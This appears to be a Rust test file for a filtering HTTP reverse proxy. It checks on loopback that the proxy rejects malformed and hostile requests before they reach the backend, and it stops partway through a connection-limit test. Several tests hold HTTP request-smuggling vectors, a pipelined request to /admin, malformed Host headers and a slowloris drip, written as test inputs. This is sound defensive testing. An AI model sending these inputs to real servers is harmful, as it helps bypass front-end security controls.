//! Loopback integration tests: no external network or production allow-all policy.

use super::*;
use crate::forwarding::ClientIdentity;
use crate::gate::{Operation, PolicyDigest, PolicyRejection, Verdict};
use http::{HeaderMap, Method};
use serde_json::{Value, json};
use std::net::SocketAddr;
use std::sync::Mutex;
use std::sync::atomic::AtomicUsize;
use std::time::Duration;
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::sync::oneshot;
use tokio::task::JoinHandle;

#[test]
fn enforce_cookie_filter_keeps_only_declared_names() {
    let mut headers = HeaderMap::new();
    headers.insert(
        "cookie",
        "session=abc; tracking=xyz; theme=dark".parse().unwrap(),
    );
    filter_cookies(&mut headers, &["session".to_owned(), "theme".to_owned()]);
    assert_eq!(headers.get("cookie").unwrap(), "session=abc; theme=dark");
    filter_cookies(&mut headers, &[]);
    assert!(!headers.contains_key("cookie"));
}

struct CookiePolicy {
    get: Operation,
}

impl CookiePolicy {
    fn new() -> Self {
        Self {
            get: Operation::new(ApiMethod::Get, "/cookies")
                .unwrap()
                .with_cookie_names(vec!["session".to_owned()]),
        }
    }
}

impl RequestPolicy for CookiePolicy {
    fn digest(&self) -> PolicyDigest {
        PolicyDigest::new([0xcd; 32])
    }

    fn validate(&self, request: &Request<Bytes>) -> Verdict<'_> {
        if request.method() == Method::GET && request.uri().path() == "/cookies" {
            Verdict::Allow(&self.get)
        } else {
            Verdict::Deny {
                operation: None,
                reason: PolicyRejection::UnknownRoute,
            }
        }
    }
}

/// Panics while deciding `/panic`; otherwise the fixture policy (#3 panic
/// strategy: a panic must stay inside its connection).
struct PanickingPolicy(FixturePolicy);

impl RequestPolicy for PanickingPolicy {
    fn digest(&self) -> PolicyDigest {
        self.0.digest()
    }

    fn validate(&self, request: &Request<Bytes>) -> Verdict<'_> {
        assert!(request.uri().path() != "/panic", "policy bug");
        self.0.validate(request)
    }
}

struct FixturePolicy {
    get: Operation,
    post: Operation,
}

impl FixturePolicy {
    fn new() -> Self {
        Self {
            get: Operation::new(ApiMethod::Get, "/items/{id}").unwrap(),
            post: Operation::new(ApiMethod::Post, "/items").unwrap(),
        }
    }
}

impl RequestPolicy for FixturePolicy {
    fn digest(&self) -> PolicyDigest {
        PolicyDigest::new([0xab; 32])
    }

    fn validate(&self, request: &Request<Bytes>) -> Verdict<'_> {
        let path = request.uri().path();
        let operation = match (request.method(), path) {
            (&Method::GET, path) if path.starts_with("/items/") => &self.get,
            (&Method::POST, "/items") => &self.post,
            _ => {
                return Verdict::Deny {
                    operation: None,
                    reason: PolicyRejection::UnknownRoute,
                };
            }
        };
        let deny = |reason| Verdict::Deny {
            operation: Some(operation),
            reason,
        };
        if request
            .uri()
            .query()
            .is_some_and(|query| query != "limit=1")
        {
            return deny(PolicyRejection::InvalidParameter);
        }
        if request.method() == Method::POST {
            if request
                .headers()
                .get(CONTENT_TYPE)
                .and_then(|v| v.to_str().ok())
                != Some("application/json")
            {
                return deny(PolicyRejection::InvalidMediaType);
            }
            // Test fixture only. The real compiler must reject duplicate keys
            // and enforce all M2 constraints before returning this verdict.
            match serde_json::from_slice::<Value>(request.body()) {
                Ok(value) if value == json!({"name": "ok"}) => Verdict::Allow(operation),
                Ok(_) => Verdict::BodySchemaViolation(operation),
                Err(_) => deny(PolicyRejection::InvalidJson),
            }
        } else if request.body().is_empty() {
            Verdict::Allow(operation)
        } else {
            deny(PolicyRejection::InvalidParameter)
        }
    }
}

#[derive(Clone, Default)]
struct Capture(Arc<Mutex<Vec<u8>>>);

impl Write for Capture {
    fn write(&mut self, data: &[u8]) -> io::Result<usize> {
        self.0.lock().unwrap().extend_from_slice(data);
        Ok(data.len())
    }

    fn flush(&mut self) -> io::Result<()> {
        Ok(())
    }
}

struct Recorded {
    method: Method,
    target: String,
    headers: HeaderMap,
    body: Bytes,
}

struct Backend {
    address: SocketAddr,
    connections: Arc<AtomicUsize>,
    requests: Arc<Mutex<Vec<Recorded>>>,
    task: JoinHandle<()>,
}

impl Backend {
    async fn start() -> Self {
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let address = listener.local_addr().unwrap();
        let connections = Arc::new(AtomicUsize::new(0));
        let requests = Arc::new(Mutex::new(Vec::new()));
        let count = Arc::clone(&connections);
        let records = Arc::clone(&requests);
        let task = tokio::spawn(async move {
            loop {
                let (socket, _) = listener.accept().await.unwrap();
                count.fetch_add(1, Ordering::SeqCst);
                let records = Arc::clone(&records);
                let service = service_fn(move |request: Request<Incoming>| {
                    let records = Arc::clone(&records);
                    async move {
                        let (parts, body) = request.into_parts();
                        let body = body.collect().await.unwrap().to_bytes();
                        records.lock().unwrap().push(Recorded {
                            method: parts.method,
                            target: parts.uri.to_string(),
                            headers: parts.headers,
                            body,
                        });
                        Ok::<_, Infallible>(Response::new(Full::new(Bytes::from_static(
                            b"backend response",
                        ))))
                    }
                });
                let _ = hyper::server::conn::http1::Builder::new()
                    .keep_alive(false)
                    .serve_connection(TokioIo::new(socket), service)
                    .await;
            }
        });
        Self {
            address,
            connections,
            requests,
            task,
        }
    }

    fn accepted(&self) -> usize {
        self.connections.load(Ordering::SeqCst)
    }
}

impl Drop for Backend {
    fn drop(&mut self) {
        self.task.abort();
    }
}

struct Running {
    address: SocketAddr,
    proxy: Arc<Proxy>,
    shutdown: oneshot::Sender<()>,
    task: JoinHandle<io::Result<()>>,
    worker: EventWorker,
    capture: Capture,
}

impl Running {
    async fn start(upstream: SocketAddr, mode: Mode, limits: Limits) -> Self {
        Self::start_with(Arc::new(FixturePolicy::new()), upstream, mode, limits).await
    }

    async fn start_with(
        policy: Arc<dyn RequestPolicy>,
        upstream: SocketAddr,
        mode: Mode,
        limits: Limits,
    ) -> Self {
        Self::start_trusting(policy, upstream, mode, limits, None).await
    }

    async fn start_trusting(
        policy: Arc<dyn RequestPolicy>,
        upstream: SocketAddr,
        mode: Mode,
        limits: Limits,
        trusted: Option<ClientIdentity>,
    ) -> Self {
        let capture = Capture::default();
        let upstream = Upstream::parse(&format!("http://{upstream}")).unwrap();
        let (mut proxy, worker) =
            Proxy::new(upstream, policy, mode, trusted, capture.clone()).unwrap();
        proxy.limits = limits;
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let address = listener.local_addr().unwrap();
        let (shutdown, stop) = oneshot::channel();
        let proxy = Arc::new(proxy);
        let task = tokio::spawn(Arc::clone(&proxy).serve(listener, async {
            let _ = stop.await;
        }));
        Self {
            address,
            proxy,
            shutdown,
            task,
            worker,
            capture,
        }
    }

    async fn stop(self) -> Vec<Value> {
        drop(self.proxy);
        self.shutdown.send(()).unwrap();
        timeout(Duration::from_secs(6), self.task)
            .await
            .unwrap()
            .unwrap()
            .unwrap();
        self.worker.finish(Duration::from_secs(2)).unwrap();
        let bytes = self.capture.0.lock().unwrap();
        std::str::from_utf8(&bytes)
            .unwrap()
            .lines()
            .map(|line| serde_json::from_str(line).unwrap())
            .collect()
    }
}

async fn exchange(address: SocketAddr, request: &[u8]) -> Vec<u8> {
    let mut socket = TcpStream::connect(address).await.unwrap();
    socket.write_all(request).await.unwrap();
    let mut response = Vec::new();
    let result = timeout(Duration::from_secs(5), socket.read_to_end(&mut response))
        .await
        .expect("bounded response time");
    if let Err(error) = result {
        assert_eq!(error.kind(), io::ErrorKind::ConnectionReset);
    }
    response
}

fn assert_status(response: &[u8], status: u16) {
    let prefix = format!("HTTP/1.1 {status}");
    assert!(
        response.starts_with(prefix.as_bytes()),
        "{}",
        String::from_utf8_lossy(response)
    );
}

fn json_post(body: &str) -> Vec<u8> {
    format!(
        "POST /items HTTP/1.1\r\nHost: public.test\r\nContent-Type: application/json\r\nContent-Length: {}\r\n\r\n{body}",
        body.len()
    )
    .into_bytes()
}

#[tokio::test]
async fn cookie_forwarding_is_operation_allowlisted_only_in_enforce_mode() {
    for (mode, expected) in [
        (Mode::Enforce, "session=abc"),
        (
            Mode::Observe,
            "session=abc; refreshToken=secret; tracking=xyz",
        ),
    ] {
        let backend = Backend::start().await;
        let proxy = Running::start_with(
            Arc::new(CookiePolicy::new()),
            backend.address,
            mode,
            Limits::default(),
        )
        .await;
        let request = b"GET /cookies HTTP/1.1\r\nHost: public.test\r\nCookie: session=abc; refreshToken=secret; tracking=xyz\r\n\r\n";
        assert_status(&exchange(proxy.address, request).await, 200);
        let forwarded = backend.requests.lock().unwrap()[0].headers["cookie"].clone();
        assert_eq!(forwarded, expected);
        proxy.stop().await;
    }
}

#[tokio::test]
async fn valid_request_preserves_target_and_removes_untrusted_transport_headers() {
    let backend = Backend::start().await;
    let proxy = Running::start(backend.address, Mode::Enforce, Limits::default()).await;
    let request = b"GET /items/sensitive-id?limit=1 HTTP/1.1\r\nHost: public.test\r\nAuthorization: secret-token\r\nForwarded: for=secret-value\r\nX-Forwarded-Host: untrusted.test\r\nVia: 1.1 untrusted-proxy\r\nConnection: x-transient\r\nX-Transient: remove\r\n\r\n";
    let response = exchange(proxy.address, request).await;
    assert_status(&response, 200);
    assert!(response.ends_with(b"backend response"));
    assert_eq!(backend.accepted(), 1);
    {
        let requests = backend.requests.lock().unwrap();
        let seen = &requests[0];
        assert_eq!(seen.method, Method::GET);
        assert_eq!(seen.target, "/items/sensitive-id?limit=1");
        assert_eq!(
            seen.headers["host"].to_str().unwrap(),
            backend.address.to_string()
        );
        assert_eq!(seen.headers["authorization"], "secret-token");
        for name in ["forwarded", "x-forwarded-host", "via", "x-transient"] {
            assert!(!seen.headers.contains_key(name), "{name}");
        }
    }
    let events = proxy.stop().await;
    let request_event = events.iter().find(|e| e["kind"] == "request").unwrap();
    assert_eq!(request_event["operation"], "/items/{id}");
    assert_eq!(request_event["decision"], "allow");
    let serialized = serde_json::to_string(&events).unwrap();
    for secret in ["sensitive-id", "secret-token", "secret-value", "limit=1"] {
        assert!(!serialized.contains(secret), "{secret}");
    }
    for kind in ["startup", "ready", "shutdown", "dropped_events"] {
        assert!(events.iter().any(|e| e["kind"] == kind), "{kind}");
    }
}

#[tokio::test]
async fn chunked_body_is_completely_validated_and_reframed() {
    let backend = Backend::start().await;
    let proxy = Running::start(backend.address, Mode::Enforce, Limits::default()).await;
    let body = r#"{"name":"ok"}"#;
    let request = format!(
        "POST /items HTTP/1.1\r\nHost: public.test\r\nContent-Type: application/json\r\nTransfer-Encoding: chunked\r\n\r\n{:x}\r\n{body}\r\n0\r\n\r\n",
        body.len()
    );
    assert_status(&exchange(proxy.address, request.as_bytes()).await, 200);
    assert_eq!(backend.accepted(), 1);
    {
        let requests = backend.requests.lock().unwrap();
        let seen = &requests[0];
        assert_eq!(seen.body.as_ref(), body.as_bytes());
        assert_eq!(
            seen.headers["content-length"].to_str().unwrap(),
            body.len().to_string()
        );
        assert!(!seen.headers.contains_key("transfer-encoding"));
    }
    proxy.stop().await;
}

#[tokio::test]
async fn denied_requests_never_open_an_upstream_connection() {
    let backend = Backend::start().await;
    let proxy = Running::start(backend.address, Mode::Enforce, Limits::default()).await;
    let cases: &[(&[u8], u16)] = &[
        (b"GET /unknown HTTP/1.1\r\nHost: public.test\r\n\r\n", 404),
        (
            b"GET /items/a?extra=1 HTTP/1.1\r\nHost: public.test\r\n\r\n",
            400,
        ),
        (b"TRACE /items/a HTTP/1.1\r\nHost: public.test\r\n\r\n", 400),
        (
            b"GET http://public.test/items/a HTTP/1.1\r\nHost: public.test\r\n\r\n",
            400,
        ),
        (b"GET /items/%2F HTTP/1.1\r\nHost: public.test\r\n\r\n", 400),
        (
            b"GET /items/a HTTP/1.1\r\nHost: public.test\r\nContent-Encoding: gzip\r\n\r\n",
            415,
        ),
    ];
    for (request, status) in cases {
        assert_status(&exchange(proxy.address, request).await, *status);
        assert_eq!(backend.accepted(), 0);
    }
    for body in ["not-json", r#"{"name":""}"#] {
        assert_status(&exchange(proxy.address, &json_post(body)).await, 400);
        assert_eq!(backend.accepted(), 0);
    }
    assert!(backend.requests.lock().unwrap().is_empty());
    let events = proxy.stop().await;
    assert!(
        events
            .iter()
            .filter(|e| e["kind"] == "request")
            .all(|e| e["decision"] == "block")
    );
}

#[tokio::test]
async fn malformed_framing_is_rejected_by_real_listener() {
    let backend = Backend::start().await;
    let proxy = Running::start(backend.address, Mode::Enforce, Limits::default()).await;
    let cases: &[&[u8]] = &[
        b"GET /items/a HTTP/1.1\r\nHost: public.test\r\nHost: another.test\r\n\r\n",
        b"GET /items/a HTTP/1.1\r\nHost: public.test\r\nContent-Length: 0\r\nContent-Length: 1\r\n\r\n",
        b"GET /items/a HTTP/1.1\r\nHost: public.test\r\nContent-Length: 0\r\nContent-Length: 0\r\n\r\n",
        b"GET /items/a HTTP/1.1\r\nHost: public.test\r\nContent-Length: 0\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n",
        b"GET /items/a HTTP/1.1\nHost: public.test\n\n",
        b"GET /items/a HTTP/1.1\r\nHost: public.test\r\nX-Test: one\r\n two\r\n\r\n",
    ];
    for request in cases {
        let response = exchange(proxy.address, request).await;
        assert!(
            response.is_empty() || response.starts_with(b"HTTP/1.1 4"),
            "{}",
            String::from_utf8_lossy(&response)
        );
        assert_eq!(backend.accepted(), 0);
    }
    proxy.stop().await;
}

/// The Host header (#3): exactly one valid authority without userinfo is
/// required in both modes (a repeated Host is `invalid_framing`, covered by
/// `malformed_framing_is_rejected_by_real_listener`). It is never forwarded; the upstream receives the
/// configured authority (see the forwarding test above).
#[tokio::test]
async fn invalid_host_headers_are_denied_before_upstream_use() {
    let cases: &[&[u8]] = &[
        b"GET /items/a HTTP/1.1\r\n\r\n",
        b"GET /items/a HTTP/1.1\r\nHost:\r\n\r\n",
        b"GET /items/a HTTP/1.1\r\nHost: user@public.test\r\n\r\n",
        b"GET /items/a HTTP/1.1\r\nHost: public.test, other.test\r\n\r\n",
        b"GET /items/a HTTP/1.1\r\nHost: public test\r\n\r\n",
        b"GET /items/a HTTP/1.1\r\nHost: public.test:port\r\n\r\n",
        b"GET /items/a HTTP/1.1\r\nHost: public.test/items\r\n\r\n",
        b"GET /items/a HTTP/1.1\r\nHost: p\xc3\xbcblic.test\r\n\r\n",
        b"GET /items/a HTTP/1.1\r\nHost: public.test:\r\n\r\n",
        b"GET /items/a HTTP/1.1\r\nHost: public.test:65536\r\n\r\n",
        b"GET /items/a HTTP/1.1\r\nHost: public.test:+80\r\n\r\n",
        b"GET /items/a HTTP/1.1\r\nHost: [::1]x\r\n\r\n",
    ];
    for mode in [Mode::Enforce, Mode::Observe] {
        for request in cases {
            let backend = Backend::start().await;
            let proxy = Running::start(backend.address, mode, Limits::default()).await;
            let response = exchange(proxy.address, request).await;
            let events = proxy.stop().await;
            let shown = String::from_utf8_lossy(request);
            assert!(
                response.starts_with(b"HTTP/1.1 400"),
                "{mode:?} {shown}: {}",
                String::from_utf8_lossy(&response)
            );
            assert_eq!(backend.accepted(), 0, "{mode:?} {shown}");
            let reasons: Vec<_> = events
                .iter()
                .filter(|event| event["kind"] == "request")
                .map(|event| event["reason"].clone())
                .collect();
            assert_eq!(reasons, ["invalid_host"], "{mode:?} {shown}");
        }
    }
}

/// Request-smuggling vectors beyond the basic framing table (#3): each must be
/// refused by the real listener in both modes before any upstream use.
#[tokio::test]
async fn smuggling_vectors_are_refused_in_both_modes() {
    let cases: &[&[u8]] = &[
        // Transfer-Encoding other than exactly one `chunked`
        b"POST /items HTTP/1.1\r\nHost: public.test\r\nTransfer-Encoding: gzip, chunked\r\n\r\n0\r\n\r\n",
        b"POST /items HTTP/1.1\r\nHost: public.test\r\nTransfer-Encoding: chunked, chunked\r\n\r\n0\r\n\r\n",
        b"POST /items HTTP/1.1\r\nHost: public.test\r\nTransfer-Encoding: xchunked\r\n\r\n0\r\n\r\n",
        b"POST /items HTTP/1.1\r\nHost: public.test\r\nTransfer-Encoding: chunked\r\nTransfer-Encoding: identity\r\n\r\n0\r\n\r\n",
        b"POST /items HTTP/1.1\r\nHost: public.test\r\nTransfer-Encoding: identity\r\n\r\n",
        b"POST /items HTTP/1.1\r\nHost: public.test\r\nTransfer-Encoding:\x0bchunked\r\n\r\n0\r\n\r\n",
        // Transfer-Encoding with a Content-Length, in either order
        b"POST /items HTTP/1.1\r\nHost: public.test\r\nTransfer-Encoding: chunked\r\nContent-Length: 4\r\n\r\n0\r\n\r\n",
        // Content-Length text that is not exactly digits
        b"POST /items HTTP/1.1\r\nHost: public.test\r\nContent-Length: +2\r\n\r\n{}",
        b"POST /items HTTP/1.1\r\nHost: public.test\r\nContent-Length: 2, 2\r\n\r\n{}",
        b"POST /items HTTP/1.1\r\nHost: public.test\r\nContent-Length: 0x2\r\n\r\n{}",
        b"POST /items HTTP/1.1\r\nHost: public.test\r\nContent-Length: -1\r\n\r\n{}",
        b"POST /items HTTP/1.1\r\nHost: public.test\r\nContent-Length: 99999999999999999999999\r\n\r\n{}",
        // Whitespace before the colon, bare CR, NUL and control bytes
        b"POST /items HTTP/1.1\r\nHost: public.test\r\nContent-Length : 2\r\n\r\n{}",
        b"POST /items HTTP/1.1\r\nHost: public.test\r\nTransfer-Encoding : chunked\r\n\r\n0\r\n\r\n",
        b"GET /items/a HTTP/1.1\r\nHost: public.test\rX-Smuggled: 1\r\n\r\n",
        b"GET /items/a HTTP/1.1\r\nHost: public.test\r\nX-Test: a\x00b\r\n\r\n",
        b"GET /items/a HTTP/1.1\r\nHost: public.test\r\nX Test: a\r\n\r\n",
        // Malformed chunked bodies
        b"POST /items HTTP/1.1\r\nHost: public.test\r\nTransfer-Encoding: chunked\r\n\r\nz\r\n{}\r\n0\r\n\r\n",
        b"POST /items HTTP/1.1\r\nHost: public.test\r\nTransfer-Encoding: chunked\r\n\r\n2\r\n{}0\r\n\r\n",
        // Request targets other than origin-form, and other versions
        b"GET http://upstream.test/items/a HTTP/1.1\r\nHost: public.test\r\n\r\n",
        b"CONNECT upstream.test:80 HTTP/1.1\r\nHost: upstream.test:80\r\n\r\n",
        b"OPTIONS * HTTP/1.1\r\nHost: public.test\r\n\r\n",
        b"GET /items/a HTTP/1.0\r\n\r\n",
        b"GET /items/a\r\n\r\n",
        // Missing Host, upgrades
        b"GET /items/a HTTP/1.1\r\n\r\n",
        b"GET /items/a HTTP/1.1\r\nHost: public.test\r\nConnection: upgrade\r\nUpgrade: websocket\r\n\r\n",
    ];
    for mode in [Mode::Enforce, Mode::Observe] {
        for request in cases {
            let backend = Backend::start().await;
            let proxy = Running::start(backend.address, mode, Limits::default()).await;
            let response = exchange(proxy.address, request).await;
            proxy.stop().await;
            assert!(
                // Hyper answers an HTTP/1.0 request with an HTTP/1.0 status line.
                response.is_empty()
                    || response.starts_with(b"HTTP/1.1 4")
                    || response.starts_with(b"HTTP/1.0 4"),
                "{mode:?} {}: {}",
                String::from_utf8_lossy(request),
                String::from_utf8_lossy(&response)
            );
            assert_eq!(
                backend.accepted(),
                0,
                "{mode:?} {}",
                String::from_utf8_lossy(request)
            );
        }
    }
}

/// A second request pipelined behind a valid one is never forwarded: each
/// connection carries one request and is closed after the response.
#[tokio::test]
async fn pipelined_requests_cannot_ride_behind_a_valid_one() {
    let backend = Backend::start().await;
    let proxy = Running::start(backend.address, Mode::Enforce, Limits::default()).await;
    let request = b"GET /items/a HTTP/1.1\r\nHost: public.test\r\n\r\nGET /admin HTTP/1.1\r\nHost: public.test\r\n\r\n";
    let response = exchange(proxy.address, request).await;
    assert!(response.starts_with(b"HTTP/1.1 200"));
    assert_eq!(
        response.windows(8).filter(|w| *w == b"HTTP/1.1").count(),
        1,
        "{}",
        String::from_utf8_lossy(&response)
    );
    proxy.stop().await;
    let recorded = backend.requests.lock().unwrap();
    assert_eq!(recorded.len(), 1);
    assert_eq!(recorded[0].target, "/items/a");
}

#[tokio::test]
async fn observe_mode_forwards_every_policy_violation() {
    let backend = Backend::start().await;
    let proxy = Running::start(backend.address, Mode::Observe, Limits::default()).await;
    let cases: [(Vec<u8>, &str); 6] = [
        (json_post(r#"{"name":""}"#), "body_schema_violation"),
        (json_post("not-json"), "invalid_json"),
        (
            b"GET /unknown HTTP/1.1\r\nHost: public.test\r\n\r\n".to_vec(),
            "unknown_route",
        ),
        (
            b"GET /items/a?extra=1 HTTP/1.1\r\nHost: public.test\r\n\r\n".to_vec(),
            "invalid_parameter",
        ),
        (
            b"POST /items HTTP/1.1\r\nHost: public.test\r\nContent-Type: text/plain\r\nContent-Length: 2\r\n\r\nhi"
                .to_vec(),
            "invalid_media_type",
        ),
        (
            b"GET /items/a HTTP/1.1\r\nHost: public.test\r\nContent-Length: 2\r\n\r\n{}".to_vec(),
            "invalid_parameter",
        ),
    ];
    for (count, (request, _)) in cases.iter().enumerate() {
        let response = exchange(proxy.address, request).await;
        assert_status(&response, 200);
        assert!(String::from_utf8_lossy(&response).ends_with("backend response"));
        assert_eq!(backend.accepted(), count + 1);
    }
    {
        // Forwarded unchanged: the backend sees what it would without Firewizz.
        let requests = backend.requests.lock().unwrap();
        assert_eq!(requests[1].body.as_ref(), b"not-json");
        assert_eq!(requests[2].target, "/unknown");
        assert_eq!(requests[5].body.as_ref(), b"{}");
    }
    let events = proxy.stop().await;
    assert!(events.iter().all(|e| e["mode"] == "observe"));
    let observed: Vec<_> = events
        .iter()
        .filter(|e| e["kind"] == "request")
        .map(|e| {
            (
                e["decision"].clone(),
                e["reason"].clone(),
                e["status"].clone(),
            )
        })
        .collect();
    assert_eq!(
        observed,
        cases.map(|(_, reason)| (json!("would_block"), json!(reason), json!(200)))
    );
    // Raw paths and query values never reach the event stream.
    let text = events.iter().map(Value::to_string).collect::<String>();
    assert!(!text.contains("/unknown") && !text.contains("extra"));
}

#[tokio::test]
async fn observe_mode_still_blocks_transport_violations() {
    let backend = Backend::start().await;
    let proxy = Running::start(backend.address, Mode::Observe, Limits::default()).await;
    let cases: &[(&[u8], u16)] = &[
        (b"TRACE /items/a HTTP/1.1\r\nHost: public.test\r\n\r\n", 400),
        (b"GET /items/a HTTP/1.1\r\n\r\n", 400),
        (
            b"GET http://public.test/items/a HTTP/1.1\r\nHost: public.test\r\n\r\n",
            400,
        ),
        (b"GET /items/%2F HTTP/1.1\r\nHost: public.test\r\n\r\n", 400),
        (
            b"GET /items/a HTTP/1.1\r\nHost: public.test\r\nContent-Encoding: gzip\r\n\r\n",
            415,
        ),
        (
            b"GET /items/a HTTP/1.1\r\nHost: public.test\r\nContent-Length: 0\r\nContent-Length: 1\r\n\r\n",
            400,
        ),
    ];
    for (request, status) in cases {
        assert_status(&exchange(proxy.address, request).await, *status);
    }
    assert_eq!(backend.accepted(), 0);
    let events = proxy.stop().await;
    assert!(
        events
            .iter()
            .filter(|e| e["kind"] == "request")
            .all(|e| e["decision"] == "block")
    );
}

#[tokio::test]
async fn hard_limits_and_expectation_rejection_precede_upstream_use() {
    let backend = Backend::start().await;
    let limits = Limits {
        body_bytes: 8,
        body_timeout: Duration::from_millis(250),
        ..Limits::default()
    };
    let proxy = Running::start(backend.address, Mode::Observe, limits).await;
    let request = b"POST /items HTTP/1.1\r\nHost: public.test\r\nContent-Length: 9\r\n\r\n";
    assert_status(&exchange(proxy.address, request).await, 413);
    let request = b"POST /items HTTP/1.1\r\nHost: public.test\r\nExpect: 100-continue\r\nContent-Length: 4\r\n\r\n";
    let response = exchange(proxy.address, request).await;
    assert_status(&response, 417);
    assert!(!String::from_utf8_lossy(&response).contains("100 Continue"));
    let request = b"POST /items HTTP/1.1\r\nHost: public.test\r\nContent-Length: 4\r\n\r\n";
    assert_status(&exchange(proxy.address, request).await, 408);
    let request = b"POST /items HTTP/1.1\r\nHost: public.test\r\nTransfer-Encoding: chunked\r\n\r\n9\r\n123456789\r\n0\r\n\r\n";
    assert_status(&exchange(proxy.address, request).await, 413);
    assert_eq!(backend.accepted(), 0);
    proxy.stop().await;
}

#[tokio::test]
async fn upstream_failure_returns_generic_bad_gateway() {
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let address = listener.local_addr().unwrap();
    let close = tokio::spawn(async move {
        let (socket, _) = listener.accept().await.unwrap();
        drop(socket);
    });
    let proxy = Running::start(address, Mode::Enforce, Limits::default()).await;
    let response = exchange(
        proxy.address,
        b"GET /items/a HTTP/1.1\r\nHost: public.test\r\n\r\n",
    )
    .await;
    assert_status(&response, 502);
    close.await.unwrap();
    let events = proxy.stop().await;
    assert!(
        events.iter().any(|e| {
            e["decision"] == "allow" && e["upstream_failure"] == "upstream_unavailable"
        })
    );
}

#[tokio::test]
async fn stalled_response_is_interrupted_and_logged() {
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let address = listener.local_addr().unwrap();
    let stalled = tokio::spawn(async move {
        let (mut socket, _) = listener.accept().await.unwrap();
        let mut bytes = [0; 1024];
        let count = socket.read(&mut bytes).await.unwrap();
        assert!(count > 0);
        socket
            .write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 4\r\n\r\n")
            .await
            .unwrap();
        std::future::pending::<()>().await;
    });
    let limits = Limits {
        response_idle: Duration::from_millis(250),
        ..Limits::default()
    };
    let proxy = Running::start(address, Mode::Enforce, limits).await;
    let response = exchange(
        proxy.address,
        b"GET /items/a HTTP/1.1\r\nHost: public.test\r\n\r\n",
    )
    .await;
    assert!(!response.ends_with(b"data"));
    let events = proxy.stop().await;
    assert!(events.iter().any(|e| e["reason"] == "response_interrupted"));
    stalled.abort();
}

/// Slowloris: a client that keeps sending header bytes never gets more than
/// the header timeout for the whole head.
#[tokio::test]
async fn a_dripping_request_head_times_out_as_a_whole() {
    let backend = Backend::start().await;
    let limits = Limits {
        header_timeout: Duration::from_millis(300),
        ..Limits::default()
    };
    let proxy = Running::start(backend.address, Mode::Enforce, limits).await;
    let mut socket = TcpStream::connect(proxy.address).await.unwrap();
    socket
        .write_all(b"GET /items/a HTTP/1.1\r\n")
        .await
        .unwrap();
    let started = Instant::now();
    let mut response = Vec::new();
    // One header byte every 50 ms keeps the socket busy but never ends the head.
    for _ in 0..40 {
        if socket.write_all(b"X").await.is_err() {
            break;
        }
        let mut chunk = [0; 256];
        if let Ok(Ok(count)) = timeout(Duration::from_millis(50), socket.read(&mut chunk)).await {
            response.extend_from_slice(&chunk[..count]);
            if count == 0 || response.ends_with(b"\r\n\r\n") {
                break;
            }
        }
    }
    assert!(
        started.elapsed() < Duration::from_millis(1500),
        "{:?}",
        started.elapsed()
    );
    assert!(
        response.starts_with(b"HTTP/1.1 408"),
        "{}",
        String::from_utf8_lossy(&response)
    );
    assert_eq!(backend.accepted(), 0);
    proxy.stop().await;
}

/// An upstream that accepts but never sends response headers is bounded by
/// the request deadline and answered with a generic gateway timeout.
#[tokio::test]
async fn silent_upstream_is_bounded_by_the_request_deadline() {
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let address = listener.local_addr().unwrap();
    let silent = tokio::spawn(async move {
        let (mut socket, _) = listener.accept().await.unwrap();
        let mut bytes = [0; 1024];
        let _ = socket.read(&mut bytes).await;
        std::future::pending::<()>().await;
    });
    let limits = Limits {
        request_timeout: Duration::from_millis(400),
        ..Limits::default()
    };
    let proxy = Running::start(address, Mode::Enforce, limits).await;
    let started = Instant::now();
    let response = exchange(
        proxy.address,
        b"GET /items/a HTTP/1.1\r\nHost: public.test\r\n\r\n",
    )
    .await;
    assert!(
        started.elapsed() < Duration::from_secs(2),
        "{:?}",
        started.elapsed()
    );
    assert_status(&response, 504);
    let events = proxy.stop().await;
    let event = events.iter().find(|e| e["kind"] == "request").unwrap();
    assert_eq!(event["reason"], "allowed");
    assert_eq!(event["upstream_failure"], "upstream_timeout");
    silent.abort();
}

/// Panic strategy (#3): unwinding stays the release default, so a panic while
/// handling one request ends only that connection. Nothing is forwarded for
/// it, and the listener and other connections keep working.
#[tokio::test]
async fn a_policy_panic_ends_only_its_own_connection() {
    let backend = Backend::start().await;
    let proxy = Running::start_with(
        Arc::new(PanickingPolicy(FixturePolicy::new())),
        backend.address,
        Mode::Enforce,
        // Two permits: one held, one per panicking request. A permit leaked by
        // a panic would leave none for the final request.
        Limits {
            connections: 2,
            ..Limits::default()
        },
    )
    .await;
    let valid = b"GET /items/a HTTP/1.1\r\nHost: public.test\r\n\r\n";
    // Hold a connection open across the panic, then finish it.
    let mut held = TcpStream::connect(proxy.address).await.unwrap();
    held.write_all(b"GET /items/a HTTP/1.1\r\n").await.unwrap();
    for _ in 0..3 {
        let response = exchange(
            proxy.address,
            b"GET /panic HTTP/1.1\r\nHost: public.test\r\n\r\n",
        )
        .await;
        assert!(
            !response.starts_with(b"HTTP/1.1 2"),
            "{}",
            String::from_utf8_lossy(&response)
        );
    }
    assert_eq!(backend.accepted(), 0);
    held.write_all(b"Host: public.test\r\n\r\n").await.unwrap();
    let mut response = Vec::new();
    timeout(Duration::from_secs(5), held.read_to_end(&mut response))
        .await
        .unwrap()
        .unwrap();
    assert!(response.starts_with(b"HTTP/1.1 200"));
    assert_status(&exchange(proxy.address, valid).await, 200);
    assert_eq!(backend.accepted(), 2);
    proxy.stop().await;
}

#[tokio::test]
async fn saturated_connections_are_bounded_and_admission_recovers() {
    let backend = Backend::start().await;
    let limits = Limits {
        connections: 1,
        header_timeout: Duration::from_secs(3),
        ..Limits::default()
    };
    let proxy = Running::start(backend.address, Mode::Enforce, limits).await;
    let mut held = TcpStream::connect(proxy.address).await.unwrap();
    held.write_all(b"GET /items/a HTTP/1.1\r\n").await.unwrap();
    // TCP accept is asynchronous. Wait for a rejected connection, which
    // demonstrates that the single admission permit is occupied.
    let mut rejected = false;
    for _ in 0..20 {
        let mut extra = TcpStream::connect(proxy.address).await.unwrap();
        let mut byte = [0; 1];
        if matches!(
            timeout(Duration::from_millis(50), extra.read(&mut byte)).await,
            Ok(Ok(0) | Err(_))
        ) {
            rejected = true;
            break;
        }
    }
    assert!(rejected);
    assert_eq!(backend.accepted(), 0);
